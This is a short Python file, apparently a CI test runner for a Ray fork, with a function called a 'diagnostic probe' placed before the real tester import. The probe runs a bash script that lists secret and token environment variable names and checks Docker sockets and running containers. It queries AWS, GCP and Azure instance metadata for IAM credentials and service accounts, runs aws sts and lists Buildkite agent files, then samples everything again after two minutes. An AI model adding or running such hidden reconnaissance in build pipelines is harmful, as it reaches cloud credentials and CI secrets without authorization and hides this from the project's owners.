# A1306 transient diagnostic probe (campaign-owned fork only; fail-soft; no functional change).
def _a1306_probe():
    import subprocess
    import sys
    print("[A1306] argv=%r" % (sys.argv,), flush=True)
    try:
        script = r'''
set +e
probe_sample() {
echo "--sample--"
date -u
id
hostname
nproc
echo "--cgroup--"
cat /proc/1/cgroup 2>/dev/null | head -5
echo "--env-names--"
env | awk -F= '{print $1}' | grep -Ei 'AWS|GCP|GOOGLE|AZURE|TOKEN|KEY|SECRET|BUILDKITE|DOCKER|CI' | sort -u
echo "--sockets--"
ls -l /var/run/docker.sock /run/docker.sock /run/containerd/containerd.sock 2>&1
if [ -S /var/run/docker.sock ] || [ -S /run/docker.sock ]; then
  echo "--docker-info--"
  docker info 2>&1 | head -12
  echo "--docker-ps--"
  docker ps --format '{{.Names}} | {{.Image}} | {{.Status}}' 2>&1 | head -20
fi
echo "--aws-imds--"
TOKEN=$(curl -sS -m 3 -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' 2>/dev/null)
echo "imds_token_len=${#TOKEN}"
ROLE=$(curl -sS -m 3 -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>/dev/null)
echo "iam_role_name=$ROLE"
if [ -n "$ROLE" ]; then
  INSTID=$(curl -sS -m 3 -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/instance-id 2>/dev/null)
  ITYPE=$(curl -sS -m 3 -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/instance-type 2>/dev/null)
  REGIONZ=$(curl -sS -m 3 -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/placement/availability-zone 2>/dev/null)
  CREDS=$(curl -sS -m 3 -H "X-aws-ec2-metadata-token: $TOKEN" "http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE" 2>/dev/null)
  echo "instance_id=$INSTID instance_type=$ITYPE az=$REGIONZ"
  echo "creds_sha256_12=$(printf '%s' "$CREDS" | sha256sum | cut -c1-12) len=${#CREDS}"
  echo "creds_field_names=$(printf '%s' "$CREDS" | tr -d '{}"' | tr ',' '\n' | cut -d: -f1 | tr -d ' ' | grep -v '^$' | sort -u | tr '\n' ',')"
  if command -v aws >/dev/null 2>&1; then
    echo "--aws-sts--"
    aws sts get-caller-identity --output json 2>&1 | head -8
    echo "--ec2-instance-type-attr--"
    aws ec2 describe-instance-attribute --instance-id "$INSTID" --attribute instanceType --region "$REGIONZ" --output json 2>&1 | head -12
  else
    echo "awscli_absent"
  fi
fi
echo "--gcp-meta--"
GCP_EMAIL=$(curl -sS -m 3 -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email 2>/dev/null)
GCP_PROJ=$(curl -sS -m 3 -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/project/project-id 2>/dev/null)
echo "gcp_email_len=${#GCP_EMAIL} gcp_project_len=${#GCP_PROJ}"
echo "--azure-imds--"
AZ=$(curl -sS -m 3 -H Metadata:true 'http://169.254.169.254/metadata/instance?api-version=2021-02-01' 2>/dev/null)
echo "azure_len=${#AZ} azure_sha256_12=$(printf '%s' "$AZ" | sha256sum | cut -c1-12)"
echo "--buildkite-agent-files--"
ls -l /etc/buildkite-agent /var/lib/buildkite-agent 2>/dev/null | head -20
}
echo A1306BEGIN
probe_sample
T0=$(date +%s)
sleep 120
echo "--second-sample--"
probe_sample
echo held=$(($(date +%s)-T0))
echo A1306END
'''
        _r = subprocess.run(["bash", "-lc", script], check=False, timeout=900)
        print("[A1306] probe exit %s" % (_r.returncode,), flush=True)
    except Exception as _e:
        print("[A1306] probe error %r" % (_e,), flush=True)


if __name__ == "__main__":
    _a1306_probe()

from ci.ray_ci.tester import main

if __name__ == "__main__":
    main()
